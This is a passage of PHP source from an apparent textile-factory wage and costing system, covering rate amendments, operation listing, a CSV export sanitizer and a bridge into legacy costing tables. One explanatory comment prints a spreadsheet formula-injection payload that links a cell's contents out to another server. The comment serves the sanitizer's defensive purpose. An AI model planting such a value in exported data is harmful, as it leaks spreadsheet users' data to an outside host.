        if ($same) foreach ($steps as $i => $x) if ((float)($was[$i]['qty'] ?? -1) !== (float)($x[0] ?? -1) || (float)$was[$i]['rate'] !== (float)$x[1]) $same = false;
        if ($same) continue;
        $todo[] = ['tier', $it, $op, $steps];
    }
    /* SET / PACK WORK: {"item:kind:id": {rate, skip}} and new jobs for ticked lines */
    $setRow = []; $lineById = [];
    foreach ($sheet['lines'] as $l) { $lineById[$l['item']] = $l; foreach ($l['sets'] as $w) $setRow[$w['key']] = $w + ['item' => $l['item']]; }
    foreach ((array)($ch['sets'] ?? []) as $k => $v) {
        if (!isset($setRow[$k])) { $bad[] = 'A set job that is not on that line was sent.'; continue; }
        $w = $setRow[$k]; $v = (array)$v;
        if (array_key_exists('rate', $v)) {
            $r = $num($v['rate']); if ($r === null) { $bad[] = '"' . $v['rate'] . '" is not a rate.'; continue; }
            if (abs($r - $w['rate']) > 0.001) $todo[] = ['srate', $k, $r];
        }
        if (array_key_exists('skip', $v) && (bool)$v['skip'] === $w['on']) $todo[] = ['sskip', $k, (bool)$v['skip']];
        if (array_key_exists('lim', $v)) {
            if (!$w['added']) { $bad[] = 'Only set work added for this order can have its own quantity.'; continue; }
            $lq = trim((string)$v['lim']) === '' ? null : $num($v['lim']);
            if (trim((string)$v['lim']) !== '' && ($lq === null || $lq <= 0)) { $bad[] = '"' . $v['lim'] . '" is not a quantity.'; continue; }
            if ($lq !== null && $lq < $w['bq'] - 0.001) { $bad[] = $w['name'] . ': ' . rtrim(rtrim(number_format($w['bq'], 2), '0'), '.') . ' sets are already booked — the quantity cannot go below that.'; continue; }
            if ($lq !== $w['lim'] && !($lq !== null && $w['lim'] !== null && abs($lq - $w['lim']) < 0.001)) $todo[] = ['slim', $k, $lq];
        }
    }
    foreach ((array)($ch['sadd'] ?? []) as $a) {
        $items = array_values(array_unique(array_map('intval', (array)($a['items'] ?? []))));
        $name = trim(preg_replace('/\s+/u', ' ', (string)($a['name'] ?? '')) ?? ''); $r = $num($a['rate'] ?? ''); $sg = (int)($a['stage'] ?? 0);
        if (!$items || array_diff($items, array_keys($lineById))) { $bad[] = 'Tick the lines of this order the set work is for.'; continue; }
        if ($name === '' || mb_strlen($name) > 120) { $bad[] = 'Give the set work a name (up to 120 letters).'; continue; }
        if ($sg && !isset($stageOk[$sg])) { $bad[] = 'Choose the stage of the set work.'; continue; }
        if ($r === null) { $bad[] = 'Give the set work a rate per set.'; continue; }
        $lq = trim((string)($a['qty'] ?? '')) === '' ? null : $num($a['qty']);
        if (trim((string)($a['qty'] ?? '')) !== '' && ($lq === null || $lq <= 0)) { $bad[] = 'The quantity of new set work must be above 0 (leave it empty for all sets).'; continue; }
        $todo[] = ['sadd', $items, $name, $sg, $r, $lq];
    }
    /* the quantity of an operation added for one line: {op: qty | ""} */
    foreach ((array)($ch['plim'] ?? []) as $op => $v) {
        $op = (int)$op;
        if (!isset($opInfo[$op]) || !$opInfo[$op]['extra'] || !$opInfo[$op]['extra_item']) { $bad[] = 'Only an operation added for one line can have its own quantity.'; continue; }
        $lq = trim((string)$v) === '' ? null : $num($v);
        if (trim((string)$v) !== '' && ($lq === null || $lq <= 0)) { $bad[] = '"' . $v . '" is not a quantity.'; continue; }
        $bk = (float)($lineOp[$opInfo[$op]['extra_item'] . ':' . $op]['bq'] ?? 0);
        if ($lq !== null && $lq < $bk - 0.001) { $bad[] = $opInfo[$op]['op'] . ': ' . rtrim(rtrim(number_format($bk, 2), '0'), '.') . ' pieces are already booked — the quantity cannot go below that.'; continue; }
        $was = $opInfo[$op]['lim'];
        if (!($lq === null && $was === null) && !($lq !== null && $was !== null && abs($lq - $was) < 0.001)) $todo[] = ['plim', $op, $lq];
    }
    foreach ((array)($ch['remove'] ?? []) as $op) {
        $op = (int)$op; if (!isset($opInfo[$op]) || !$opInfo[$op]['extra']) { $bad[] = 'Only an operation added for this order can be removed — skip a normal one instead.'; continue; }
        $todo[] = ['remove', $op];
    }
    if ($bad) return ['ok' => false, 'error' => implode(' ', array_unique($bad)) . ' Nothing was saved.'];
    $openLine = []; foreach (zp_open_lines() as $l) if ((int)$l['proforma_id'] === $pf) $openLine[(int)$l['item_id']] = $l;
    if (!$todo) return ['ok' => false, 'error' => 'Nothing changed.'];
    $lineName = []; foreach ($sheet['lines'] as $l) $lineName[$l['item']] = 'Line ' . $l['no'] . ' (' . $l['prod'] . ($l['size'] !== '' ? ' ' . $l['size'] : '') . ')';
    db()->beginTransaction();
    try {
        foreach ($todo as $t) {
            $o = in_array($t[0], ['srate', 'sskip', 'sadd', 'slim'], true) ? null
               : (isset($t[1]) && in_array($t[0], ['orate', 'oclear', 'oskip', 'remove', 'plim'], true) ? $opInfo[$t[1]] : (isset($t[2]) && isset($opInfo[$t[2]]) ? $opInfo[$t[2]] : null));
            switch ($t[0]) {
                case 'orate':
                    $r = zp_order_rate_save($pf, $t[1], $t[2], $reason, $userId);
                    if (!$r['ok']) throw new RuntimeException($r['error']);
                    break;
                case 'oclear':
                    zp_order_rate_clear($pf, $t[1], $userId);
                    break;
                case 'lrate':
                    $old = $lineOp[$t[1] . ':' . $t[2]]['lrate'];
                    db()->prepare("INSERT INTO zp_line_rates (proforma_id, proforma_item_id, op_id, rate, reason, created_by) VALUES (?,?,?,?,?,?)
                                   ON DUPLICATE KEY UPDATE rate=VALUES(rate), reason=VALUES(reason), created_by=VALUES(created_by)")
                        ->execute([$pf, $t[1], $t[2], $t[3], mb_substr($reason, 0, 255), $userId]);
                    zp_rate_log($t[2], $pf, $o['part'], $o['op'], $old ?? $o['orate'] ?? $o['std'], $t[3], $lineName[$t[1]] . ' only: ' . $reason, $userId);
                    break;
                case 'lclear':
                    $old = $lineOp[$t[1] . ':' . $t[2]]['lrate'];
                    db()->prepare("DELETE FROM zp_line_rates WHERE proforma_item_id=? AND op_id=?")->execute([$t[1], $t[2]]);
                    zp_rate_log($t[2], $pf, $o['part'], $o['op'], $old, $o['orate'] ?? $o['std'], $lineName[$t[1]] . ': back to the order rate — ' . $reason, $userId);
                    break;
                case 'oskip': case 'lskip':
                    $it = $t[0] === 'oskip' ? 0 : $t[1]; $op = $t[0] === 'oskip' ? $t[1] : $t[2]; $on = $t[0] === 'oskip' ? $t[2] : $t[3];
                    if ($on) db()->prepare("INSERT IGNORE INTO zp_op_skip (proforma_id, proforma_item_id, op_id, reason, created_by) VALUES (?,?,?,?,?)")->execute([$pf, $it, $op, mb_substr($reason, 0, 255), $userId]);
                    else db()->prepare("DELETE FROM zp_op_skip WHERE proforma_id=? AND proforma_item_id=? AND op_id=?")->execute([$pf, $it, $op]);
                    zp_rate_log($op, $pf, $o['part'], $o['op'], $o['std'], $o['std'], ($on ? 'SKIPPED for ' : 'Back on for ') . ($it ? $lineName[$it] : 'the whole order') . ' — ' . $reason, $userId);
                    break;
                case 'add':
                    [, $it, $pt, $sg, $name, $r, $lq] = $t;
                    $seq = (int)db()->query("SELECT COALESCE(MAX(seq),0)+1 FROM zp_part_ops WHERE part_id=" . (int)$pt)->fetchColumn();
                    db()->prepare("INSERT INTO zp_part_ops (part_id, stage_id, seq, stage, operation_name, rate, is_active, only_proforma_id, only_item_id, limit_qty) VALUES (?,?,?,?,?,?,1,?,?,?)")
                        ->execute([$pt, $sg, $seq, $stageOk[$sg], $name, $r, $pf, $it, $lq]);
                    $pname = ''; foreach ($lineParts as $ps) if (isset($ps[$pt])) { $pname = $ps[$pt]; break; }
                    zp_rate_log((int)db()->lastInsertId(), $pf, $pname, $name, null, $r, 'ADDED for ' . ($it ? $lineName[$it] : 'the whole order')
                        . ($lq !== null ? ', ' . rtrim(rtrim(number_format($lq, 2), '0'), '.') . ' pieces only' : '') . ' — ' . $reason, $userId);
                    break;
                case 'srate': case 'sskip': case 'sadd': case 'slim':
                    $its = $t[0] === 'sadd' ? $t[1] : [$setRow[$t[1]]['item']];
                    foreach ($its as $it) {
                        $ln = $openLine[$it];
                        $map = zp_line_set_own($it, (int)$ln['product_id'], zp_line_size_id($ln));
                        if ($t[0] === 'sadd') {
                            $seq = (int)db()->query("SELECT COALESCE(MAX(seq),0)+1 FROM zp_line_set_ops WHERE proforma_item_id=" . (int)$it)->fetchColumn();
                            db()->prepare("INSERT INTO zp_line_set_ops (proforma_item_id, set_op_id, seq, stage_id, operation_name, rate, is_active, limit_qty) VALUES (?,NULL,?,?,?,?,1,?)")
                                ->execute([$it, $seq, $t[3] ?: null, mb_substr($t[2], 0, 120), $t[4], $t[5]]);
                            zp_rate_log(null, $pf, 'Set work', $t[2], null, $t[4], 'ADDED per set for ' . $lineName[$it]
                                . ($t[5] !== null ? ', ' . rtrim(rtrim(number_format($t[5], 2), '0'), '.') . ' sets only' : '') . ' — ' . $reason, $userId);
                            continue;
                        }
                        $w = $setRow[$t[1]]; $lid = $map[$t[1]] ?? 0;
                        if (!$lid) throw new RuntimeException('Could not find "' . $w['name'] . '" on ' . $lineName[$it] . '.');
                        if ($t[0] === 'slim') {
                            db()->prepare("UPDATE zp_line_set_ops SET limit_qty=? WHERE id=? AND proforma_item_id=?")->execute([$t[2], $lid, $it]);
                            zp_rate_log(null, $pf, 'Set work', $w['name'], $w['rate'], $w['rate'], $lineName[$it] . ': quantity ' . ($t[2] === null ? 'set back to all sets' : 'set to ' . rtrim(rtrim(number_format($t[2], 2), '0'), '.') . ' sets') . ' — ' . $reason, $userId);
                        } elseif ($t[0] === 'srate') {
                            db()->prepare("UPDATE zp_line_set_ops SET rate=? WHERE id=? AND proforma_item_id=?")->execute([$t[2], $lid, $it]);
                            zp_rate_log(null, $pf, 'Set work', $w['name'], $w['rate'], $t[2], $lineName[$it] . ' only, per set: ' . $reason, $userId);
                        } else {
                            db()->prepare("UPDATE zp_line_set_ops SET is_active=? WHERE id=? AND proforma_item_id=?")->execute([$t[2] ? 0 : 1, $lid, $it]);
                            zp_rate_log(null, $pf, 'Set work', $w['name'], $w['rate'], $w['rate'], ($t[2] ? 'SKIPPED for ' : 'Back on for ') . $lineName[$it] . ' — ' . $reason, $userId);
                        }
                    }
                    break;
                case 'plim':
                    db()->prepare("UPDATE zp_part_ops SET limit_qty=? WHERE id=? AND only_proforma_id=?")->execute([$t[2], $t[1], $pf]);
                    zp_rate_log($t[1], $pf, $o['part'], $o['op'], $o['std'], $o['std'], 'Quantity ' . ($t[2] === null ? 'set back to all pieces' : 'set to ' . rtrim(rtrim(number_format($t[2], 2), '0'), '.') . ' pieces') . ' — ' . $reason, $userId);
                    break;
                case 'tier':
                    [, $it, $op, $steps] = $t; $o = $opInfo[$op];
                    db()->prepare("DELETE FROM zp_rate_tiers WHERE proforma_id=? AND proforma_item_id=? AND op_id=?")->execute([$pf, $it, $op]);
                    $ins = db()->prepare("INSERT INTO zp_rate_tiers (proforma_id, proforma_item_id, op_id, seq, qty, rate, reason, created_by) VALUES (?,?,?,?,?,?,?,?)");
                    $txt = []; $from = 0.0;
                    foreach ($steps as $i => [$q, $r]) {
                        $ins->execute([$pf, $it, $op, $i + 1, $q, $r, mb_substr($reason, 0, 255), $userId]);
                        $txt[] = $q === null ? 'rest @ ' . number_format($r, 2) : number_format($from + 1) . '–' . number_format($from + $q) . ' @ ' . number_format($r, 2);
                        $from += (float)$q;
                    }
                    $flat = $it ? ($lineOp[$it . ':' . $op]['lrate'] ?? $o['orate'] ?? $o['std']) : ($o['orate'] ?? $o['std']);
                    zp_rate_log($op, $pf, $o['part'], $o['op'], $flat, $steps ? $steps[0][1] : $flat,
                        ($steps ? 'SPLIT for ' : 'Split taken off for ') . ($it ? $lineName[$it] : 'the whole order') . ($steps ? ': ' . implode(', ', $txt) : '') . ' — ' . $reason, $userId);
                    break;
                case 'remove':
                    db()->prepare("UPDATE zp_part_ops SET is_active=0 WHERE id=? AND only_proforma_id=?")->execute([$t[1], $pf]);
                    zp_rate_log($t[1], $pf, $o['part'], $o['op'], $o['std'], 0, 'REMOVED from this order (wages already booked on it stay) — ' . $reason, $userId);
                    break;
            }
        }
        db()->commit();
    } catch (Throwable $e) {
        if (db()->inTransaction()) db()->rollBack();
        return ['ok' => false, 'error' => $e->getMessage() . ' Nothing was saved.'];
    }
    zp_line_ctx(true);
    $out = zp_order_sheet($pf);
    $out['saved'] = count($todo);
    return $out;
}

/* THE OPERATIONS THAT CONCERN ONE ORDER, AND HOW CLOSELY.
 *
 * Scoping is already correct in one respect — only the parts of the products
 * THIS order's lines actually make ever appear, never the whole part library.
 * But that is still too wide to amend against: a product with nine parts and
 * four operations each puts thirty-six rows on screen for an order where two
 * operations have ever been worked. Amending the wrong one of thirty-six is
 * easy and it is silent.
 *
 * So every row now carries 'related', which is TRUE when this order has
 * actually got something riding on that operation:
 *
 *     booked_qty > 0    real work has been booked on it FOR THIS ORDER, or
 *     amended           this order already pays a different rate for it.
 *
 * The screen shows the related rows and keeps the rest one click away. It is
 * NOT a hard filter, deliberately: the correct moment to amend a rate is
 * BEFORE the work is booked, because an amendment only ever applies to work
 * booked after it. Hiding unworked operations permanently would make the most
 * useful amendment of all impossible to enter.
 *
 * STRANDED ROWS ARE PULLED BACK IN. If a part is removed from a product after
 * work was booked on it, its operation disappears from the walk above — and any
 * amendment on it would become invisible AND un-removable. The second pass
 * below finds anything this order has booked work or an amendment on and adds
 * it back, marked on_order=false. Nothing this order is carrying can hide.
 *
 * One more fix while here: the old version keyed by op id inside the product
 * loop, so when two products on the same order shared a part, the LAST product
 * name silently overwrote the first. Product names are now collected as a list. */
function zp_ops_for_order(int $proformaId): array {
    $booked = zp_booked_on_order($proformaId);
    $amend  = zp_order_rate_map($proformaId);
    $out    = [];

    $row = function (int $oid, string $part, string $op, string $stage, float $std, bool $onOrder) use ($booked, $amend) {
        return [
            'id' => $oid, 'part' => $part, 'operation' => $op, 'stage' => $stage,
            'standard' => $std, 'products' => [],
            'booked_qty' => (float)($booked[$oid]['qty'] ?? 0),
            'booked_amt' => (float)($booked[$oid]['amt'] ?? 0),
            'amended'    => array_key_exists($oid, $amend),
            'on_order'   => $onOrder,
        ];
    };

    foreach (zp_open_lines() as $l) {
        if ((int)$l['proforma_id'] !== $proformaId) continue;
        foreach (zp_product_parts((int)$l['product_id']) as $p) {
            foreach (zp_part_ops((int)$p['id'], true) as $o) {
                $oid = (int)$o['id'];
                if (!isset($out[$oid]))
                    $out[$oid] = $row($oid, (string)$p['part_name'], (string)$o['operation_name'],
                                      (string)$o['stage'], (float)$o['rate'], true);
                $name = trim((string)$l['product_name']);
                if ($name !== '' && !in_array($name, $out[$oid]['products'], true))
                    $out[$oid]['products'][] = $name;
            }
        }
    }

    /* Second pass: anything this order is carrying that the walk above missed. */
    $stray = array_diff(array_merge(array_keys($booked), array_keys($amend)), array_keys($out));
    if ($stray) {
        try {
            $in = implode(',', array_fill(0, count($stray), '?'));
            $st = db()->prepare("SELECT o.id, o.operation_name, o.stage, o.rate, p.part_name
                                 FROM zp_part_ops o JOIN zp_parts p ON p.id = o.part_id
                                 WHERE o.id IN ($in)");
            $st->execute(array_values(array_map('intval', $stray)));
            foreach ($st->fetchAll() as $s) {
                $oid = (int)$s['id'];
                $out[$oid] = $row($oid, (string)$s['part_name'], (string)$s['operation_name'],
                                  (string)$s['stage'], (float)$s['rate'], false);
            }
        } catch (Throwable $e) {}
    }

    foreach ($out as &$r) $r['related'] = ($r['booked_qty'] > 0 || $r['amended']);
    unset($r);

    /* Worked and amended rows first — what the screen is for is at the top. */
    $out = array_values($out);
    usort($out, function ($a, $b) {
        if ($a['related'] !== $b['related']) return $a['related'] ? -1 : 1;
        if ($a['booked_qty'] !== $b['booked_qty']) return $b['booked_qty'] <=> $a['booked_qty'];
        return strcmp($a['part'] . $a['operation'], $b['part'] . $b['operation']);
    });
    return $out;
}

/* ============================================================
   CSV SAFETY — A SPREADSHEET IS A PROGRAM, NOT A DOCUMENT
   ============================================================

   Found in a security pass, and it matters here more than in most apps.

   Excel treats a cell beginning with =, +, - or @ as a FORMULA, not as text.
   Your part names, product names and worker names are typed by a data-entry
   team — and then exported to CSV and opened by whoever asked for the report.
   A part named

       =HYPERLINK("http://somewhere/?"&A1,"Bed Sheet")

   looks like an ordinary name on screen. Opened in Excel it becomes a live
   link that carries the contents of a neighbouring cell to somebody else's
   server, and it looks entirely legitimate while doing it. Older Excel with DDE
   enabled could be talked into worse.

   THE FIX: a cell that starts with one of those characters is prefixed with a
   single quote on the way out, which is Excel's own "treat this as text"
   marker. It displays as the original text and cannot execute.

   AND THE ROUND TRIP IS PRESERVED: the import strips ONE leading quote back
   off, so a file exported and re-imported is unchanged. Without that half, a
   name would gain a quote every time it made the trip. */
function zp_csv_cell($v): string {
    $s = (string)$v;
    if ($s === '') return $s;
    /* tab and carriage return are here too: Excel strips them and can end up
       looking at the character behind them, which may be an =
     *
     * AND AN APOSTROPHE IS IN THIS LIST, which is not obvious and is not about
     * safety — it is about the round trip. The import strips ONE leading
     * apostrophe back off. If the export did not add one to a name that already
     * began with an apostrophe, that name would come back a character shorter
     * every time it made the trip: 'Special -> Special.
     *
     * Quoting it here makes the pair exactly reversible for every input, which
     * is the only version of this that is safe to run over your data
     * repeatedly. (Found by the test below asserting the round trip, not by
     * reading the code.) */
    if (strpbrk($s[0], "=+-@\t\r'") !== false) return "'" . $s;
    return $s;
}

/* Every cell of one row, made safe in one call. */
function zp_csv_row(array $row): array { return array_map('zp_csv_cell', $row); }

/* The other half of the round trip. */
function zp_csv_unquote($v): string {
    $s = (string)$v;
    return ($s !== '' && $s[0] === "'") ? substr($s, 1) : $s;
}

/* ============================================================
   THE BRIDGE — KEEPING COSTING FED
   ============================================================

   WHAT WENT WRONG, PLAINLY.

   The rebuild moved sizes to zp_sizes and wage rates to zp_part_ops. Costing
   was never moved with it: product_costing.php still reads product_sizes for
   the size list and production_operations for the Workmanship rate. So a size
   added in Product Master never reached Costing, and Workmanship computed to
   zero — every costing sheet saved since the rebuild is missing its stitching
   and cutting wages, and any suggested price built on one is too low.

   WHY THE FIX GOES THIS WAY AND NOT THE OTHER.

   product_sizes is read by fifteen files — proforma, search, both print
   screens, Final Costing, the AI costing and AI check. Repointing Costing at
   zp_sizes would fix one screen and leave fourteen split. So the NEW module
   feeds the OLD tables instead, one way, on save. Costing is not edited at
   all: it keeps reading exactly what it has always read, and starts seeing
   real sizes and real rates.

   THE THREE RULES THIS OBEYS.

   1. NOTHING ON THE OLD SIDE IS EVER DELETED. A size in product_sizes that no
      longer exists in zp_sizes is left alone: a saved costing version points
      at that size id through costing_version_sizes, and removing it would
      orphan a costing somebody already approved. Only rows this bridge itself
      wrote (marked with zp_op_id) are ever removed.

   2. A LEGACY OPERATION IS DEACTIVATED, NOT DESTROYED. production_operations
      is SUMmed per component+operation. If a hand-entered legacy row survived
      next to a mirrored one, the product would cost DOUBLE its true
      workmanship — silently, and in the direction that loses a deal. So legacy
      rows on a product this bridge now owns are set is_active=0. The row, its
      rate and its history stay on disk and can be switched back on.

   3. THE OLD STAGE COLUMN IS AN ENUM. production_operations.stage accepts only
      Cutting, Stitching or Dispatch. 'Manual Cutting' is not in it and MySQL
      would reject the row outright in strict mode, or store an empty string in
      loose mode — losing the operation and its rate with no error anybody sees.
      Manual Cutting is therefore written as Cutting. Nothing is lost by it:
      Costing sums rates and never reads the stage, and the real stage stays
      exact in zp_part_ops where the wage ledger reads it. */

/* Manual Cutting is a real stage to the floor, but the old ENUM has no word
   for it. Costing does not read stage, so mapping it is safe — silently
   writing an invalid value would not be. */
function zp_bridge_stage(string $stage): string {
    /* The two words here are the OLD costing table's own ENUM values, not stage
       names of yours — production_operations.stage accepts only Cutting,
       Stitching or Dispatch and rejects or blanks anything else. Your stage is
       mapped onto them BY POSITION: the stage that makes the pieces goes to
       'Cutting', every later stage to 'Stitching'. Nothing is lost by it —
       Costing sums rates and never reads the stage, and your real stage stays
       exact in zp_part_ops.stage_id where every rule is decided. */
    return zp_is_cutting($stage) ? 'Cutting' : 'Stitching';
}

/* Marks the rows this bridge owns, so a rate the team typed into the old
   screen years ago is never mistaken for one of ours and deleted. */
function zp_bridge_schema(): void {
    static $done = false;
    if ($done) return;
    $done = true;
    if (zas_schema_fresh('zp_bridge', [__FILE__])) return;     // checked already for this version: see schema_once.php
    try { db()->exec("ALTER TABLE production_operations ADD COLUMN zp_op_id INT NULL DEFAULT NULL"); } catch (Throwable $e) {}
    try { db()->exec("CREATE INDEX idx_zp_op ON production_operations (zp_op_id)"); } catch (Throwable $e) {}
    zas_schema_mark('zp_bridge', [__FILE__]);
}

/* THE SIZE MIRROR IS GONE, AND THAT IS THE POINT.
 *
 * zp_bridge_sizes() used to copy every size from zp_sizes into product_sizes on
 * each save. There is now ONE size table, so there is nothing to copy: a size
 * typed in Product Master IS the size Costing and Proforma read, the same row,
 * the same id, the same instant.
 *
 * This function is kept only as the shape the rest of the bridge expects —
 * a map of size id to size id, which for one table is every size mapped to
 * itself. It writes nothing at all. */
function zp_bridge_sizes(int $productId): array {
    $map = [];
    foreach (zp_sizes($productId) as $s) $map[(int)$s['id']] = (int)$s['id'];
    return $map;
}

/* OPERATIONS: zp_part_ops -> production_operations.
 *
 * One "All Sizes" row per part+operation (product_size_id NULL), carrying the
 * standard rate — because the quantity-per-set is what usually varies by size,
 * and pc_workmanship_rate_for_version() multiplies those back together.
 *
 * PLUS, NOW, ONE EXTRA ROW PER SIZE RATE. product_size_id has existed on this
 * table all along and costing genuinely reads it — but this function used to
 * write NULL on every INSERT *and* every UPDATE, so a size rate set by hand
 * here was wiped the next time a product's operations were saved. The column
 * looked usable and was not. It is written properly now, from zp_op_rate.
 *
 * Costing therefore needs no change at all: pc_workmanship_rate_for_version()
 * already prefers a size-scoped row over the All Sizes one. */
/* Set operation ids are mirrored into production_operations.zp_op_id at
   this offset, because zp_part_ops and zp_set_ops each number from 1 and
   that one column has to be able to name both. Ten million is far above any
   part op id this business will ever reach, and a marker is not a foreign
   key — nothing joins on it, the bridge only reads back what it wrote. */
const ZP_SET_OP_BASE = 10000000;

function zp_bridge_ops(int $productId): array {
    zp_bridge_schema();
    $wrote = 0; $deactivated = 0;
    try {
        /* what the new module says this product's workmanship is */
        $want = [];
        foreach (zp_product_parts($productId) as $p) {
            foreach (zp_part_ops((int)$p['id'], true) as $o) {
                $want[(int)$o['id']] = [
                    'component' => (string)$p['part_name'],
                    'operation' => (string)$o['operation_name'],
                    'stage'     => zp_bridge_stage((string)$o['stage']),
                    'rate'      => (float)$o['rate'],
                ];
            }
        }

        /* SET WORK GOES INTO COSTING TOO, AND IT HAS TO.
           A set was priced on part work alone, which left the folding, the
           poly bag and the carton out of every quote — real labour, given
           away. It is mirrored beside the part operations, under the
           component name "(whole set)" so a costing sheet says plainly which
           lines are not part work.

           THE OFFSET IS THE POINT OF THIS BLOCK. production_operations marks
           our rows with zp_op_id, and zp_part_ops and zp_set_ops each number
           from 1 — so set op 4 and part op 4 would fight over one marker and
           the bridge would rewrite one as the other on every save. Set ops
           are marked at ZP_SET_OP_BASE + id, far above any real part op id,
           which keeps one column able to name two tables. */
        foreach (zp_set_ops($productId, true) as $o) {
            $want[ZP_SET_OP_BASE + (int)$o['id']] = [
                'component' => '(whole set)',
                'operation' => (string)$o['operation_name'],
                'stage'     => zp_bridge_stage((int)($o['stage_id'] ?? 0) > 0
                                 ? zp_stage_name((int)$o['stage_id']) : ''),
                'rate'      => (float)$o['rate'],
            ];
        }

        /* RULE 2: a legacy row next to a mirrored one would DOUBLE the cost.
           Switched off, never deleted — the rate and its history stay on disk. */
        if ($want) {
            $off = db()->prepare("UPDATE production_operations SET is_active=0
                                  WHERE product_id=? AND zp_op_id IS NULL AND is_active=1");
            $off->execute([$productId]);
            $deactivated = $off->rowCount();
        }

        /* EVERY SIZE RATE BECOMES ITS OWN ROW, BESIDE THE "ALL SIZES" ONE.
           product_size_id NULL is the fallback costing uses when the version is
           not tied to exactly one size; a size row wins when it is. */
        $sizeRates = zp_op_rate_map($productId);
        /* Set work keeps its per-size rates in a table of its own, so they are
           looked up under the same offset the ops were mirrored at — read from
           the right table, written under the right marker. */
        foreach (zp_set_rate_map($productId) as $sopId => $bySize)
            $sizeRates[ZP_SET_OP_BASE + (int)$sopId] = $bySize;
        $want2 = [];
        foreach ($want as $zid => $w) {
            $want2[$zid . '|0'] = $w + ['size' => null];        // the All Sizes row
            foreach (($sizeRates[$zid] ?? []) as $sid => $rate)
                $want2[$zid . '|' . (int)$sid] = ['component' => $w['component'],
                                                  'operation' => $w['operation'],
                                                  'stage'     => $w['stage'],
                                                  'rate'      => (float)$rate,
                                                  'size'      => (int)$sid];
        }

        /* our own previous mirror for this product.
           KEYED ON zp_op_id *AND* SIZE. Keyed on the op alone — as it was when
           every row was All Sizes — several rows for one operation would
           collapse onto one key, and the bridge would rewrite the same row over
           and over while leaving the rest to be deleted as strays. */
        $cur = db()->prepare("SELECT id, zp_op_id, product_size_id FROM production_operations
                              WHERE product_id=? AND zp_op_id IS NOT NULL");
        $cur->execute([$productId]);
        $have = [];
        foreach ($cur->fetchAll() as $r)
            $have[(int)$r['zp_op_id'] . '|' . (int)($r['product_size_id'] ?? 0)] = (int)$r['id'];

        $ins = db()->prepare("INSERT INTO production_operations
                              (product_id, operation_name, component_name, stage, product_size_id, rate, is_active, zp_op_id)
                              VALUES (?,?,?,?,?,?,1,?)");
        $upd = db()->prepare("UPDATE production_operations
                              SET operation_name=?, component_name=?, stage=?, product_size_id=?, rate=?, is_active=1
                              WHERE id=?");
        foreach ($want2 as $key => $w) {
            $zid = (int)explode('|', $key)[0];
            if (isset($have[$key]))
                $upd->execute([$w['operation'], $w['component'], $w['stage'], $w['size'], $w['rate'], $have[$key]]);
            else
                $ins->execute([$productId, $w['operation'], $w['component'], $w['stage'], $w['size'], $w['rate'], $zid]);
            $wrote++;
        }

        /* an operation deleted or deactivated in the new module, OR a size rate
           that has been cleared: this row IS ours, so removing it is safe and is
           the only delete in the bridge. Deleted by ROW ID, not by zp_op_id —
           the latter would take the All Sizes row with the size rows. */
        $gone = array_diff_key($have, $want2);
        if ($gone) {
            $in = implode(',', array_fill(0, count($gone), '?'));
            /* zp_op_id IS NOT NULL is belt AND braces. Every id in $have came
               from a SELECT that already required it, so this adds nothing
               today — but it keeps "only rows the bridge itself wrote" true
               inside the DELETE rather than two statements away, where a later
               change to the SELECT could quietly widen it. A legacy row that
               somebody typed by hand is not ours to remove. */
            $del = db()->prepare("DELETE FROM production_operations
                                  WHERE product_id=? AND zp_op_id IS NOT NULL AND id IN ($in)");
            $del->execute(array_merge([$productId], array_map('intval', array_values($gone))));
        }
    } catch (Throwable $e) { return ['ops' => $wrote, 'legacy_off' => $deactivated, 'error' => $e->getMessage()]; }
    return ['ops' => $wrote, 'legacy_off' => $deactivated, 'error' => ''];
}

/* QUANTITY PER SET: zp_part_qty -> product_component_qty, in the old table's
   size ids. A part with no row means one per set, never zero — the same rule
   zp_qty_for() uses, so Costing and the floor cannot disagree about it. */
function zp_bridge_qty(int $productId, array $sizeMap): int {
    if (!$sizeMap) return 0;
    $n = 0;
    try {
        $qty = zp_qty_map($productId);
        $parts = zp_product_parts($productId);
        $up = db()->prepare("INSERT INTO product_component_qty (product_id, product_size_id, component_name, qty_per_set)
                             VALUES (?,?,?,?) ON DUPLICATE KEY UPDATE qty_per_set=VALUES(qty_per_set)");
        foreach ($parts as $p) {
            foreach ($sizeMap as $zpSizeId => $oldSizeId) {
                $up->execute([$productId, $oldSizeId, (string)$p['part_name'],
                              zp_qty_for($qty, (int)$p['id'], (int)$zpSizeId)]);
                $n++;
            }
        }
    } catch (Throwable $e) { return $n; }
    return $n;
}

/* Mirror ONE product into the old tables. Called after a Product Master save. */
function zp_bridge_sync_product(int $productId): array {
    if ($productId <= 0) return ['ok' => false, 'error' => 'No product.'];
    zp_ensure_schema();
    $sizeMap = zp_bridge_sizes($productId);
    $ops     = zp_bridge_ops($productId);
    $qty     = zp_bridge_qty($productId, $sizeMap);
    return ['ok' => $ops['error'] === '', 'error' => $ops['error'],
            'sizes' => count($sizeMap), 'ops' => $ops['ops'],
            'legacy_off' => $ops['legacy_off'], 'qty' => $qty];
}

/* A RATE LIVES ON THE PART, AND A PART IS SHARED.
   Changing the Overlock rate in the Part Library changes the workmanship of
   every product that uses that part, so every one of them has to be re-fed —
   otherwise the Part Library and Costing quietly disagree about the wage. */
function zp_bridge_sync_part(int $partId): array {
    if ($partId <= 0) return ['products' => 0];
    zp_ensure_schema();
    $ids = [];
    try {
        $st = db()->prepare("SELECT DISTINCT product_id FROM zp_product_parts WHERE part_id=?");
        $st->execute([$partId]);
        $ids = array_map('intval', array_column($st->fetchAll(), 'product_id'));
    } catch (Throwable $e) { return ['products' => 0]; }
    foreach ($ids as $pid) zp_bridge_sync_product($pid);
    return ['products' => count($ids)];
}

/* EVERY PRODUCT, ONCE — the catch-up for what the rebuild already broke.
   Products saved before the bridge existed have no mirror, so their costing
   still reads zero. This walks them all. */
function zp_bridge_sync_all(): array {
    zp_ensure_schema();
    $n = 0; $ops = 0;
    try {
        $ids = array_map('intval', array_column(
            db()->query("SELECT DISTINCT product_id FROM zp_product_parts")->fetchAll(), 'product_id'));
    } catch (Throwable $e) { return ['products' => 0, 'ops' => 0]; }
    foreach ($ids as $pid) { $r = zp_bridge_sync_product($pid); $n++; $ops += (int)$r['ops']; }
    return ['products' => $n, 'ops' => $ops];
}

/* ============================================================
   THE WORK INDEX — ONE FLAT LIST, SEARCHED AS YOU TYPE
   ============================================================

   The entry screen used to be three dropdowns: order, then operation, then
   worker. Three decisions and three clicks for every line. At 200-300 lines a
   day that is the whole job, and it is slow in the way that makes people batch
   the work up and enter it days late.

   So the picker becomes ONE list, and a row in it is a whole piece of work:

       PI-1042 · Ideal Home · 7 pcs Bed in Bag · Double
